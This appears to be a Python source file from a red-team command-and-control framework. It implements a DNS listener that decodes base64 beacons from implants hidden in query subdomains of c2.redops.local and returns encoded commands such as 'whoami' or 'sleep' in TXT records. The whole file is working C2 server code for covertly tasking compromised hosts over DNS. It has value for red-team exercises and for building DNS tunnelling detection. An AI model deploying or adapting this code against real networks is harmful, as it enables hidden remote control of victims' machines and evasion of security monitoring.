from dnslib import DNSRecord, RR, QTYPE, TXT, A
from dnslib.server import DNSServer, BaseResolver
import base64, threading, json, sys, os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "../.."))
from server.db.models import db, Agent, Task
from datetime import datetime
import uuid

# Your C2 domain (use a fake one in lab: c2.redops.local)
C2_DOMAIN = "c2.redops.local"

class C2DNSResolver(BaseResolver):
    def resolve(self, request, handler):
        qname  = str(request.q.qname).rstrip(".")
        reply  = request.reply()

        # Agent beacon encoded as: <base64_json>.agents.c2.redops.local
        if qname.endswith(f".agents.{C2_DOMAIN}"):
            encoded = qname.split(".")[0]
            try:
                data     = json.loads(base64.b64decode(encoded).decode())
                agent_id = data.get("id", str(uuid.uuid4()))
                # Would normally update DB here (simplified)
                print(f"[DNS BEACON] {agent_id} | {data.get('hostname','?')}")
                # Respond with encoded task
                task_data = base64.b64encode(
                    json.dumps({"command": "whoami"}).encode()
                ).decode()
                reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT(task_data)))
            except Exception as e:
                print(f"[!] DNS parse error: {e}")
                reply.add_answer(RR(qname, QTYPE.TXT, rdata=TXT("c2xzbGVlcA==")))  # "sleep"
        else:
            reply.add_answer(RR(qname, QTYPE.A, rdata=A("127.0.0.1")))

        return reply

def start_dns_listener(port=5353):
    resolver = C2DNSResolver()
    server   = DNSServer(resolver, port=port, address="0.0.0.0")
    print(f"[*] DNS C2 listener on UDP:{port}")
    server.start_thread()

if __name__ == "__main__":
    start_dns_listener()
    print("[*] Press Ctrl+C to stop")
    try:
        while True: pass
    except KeyboardInterrupt:
        print("\n[*] DNS listener stopped")
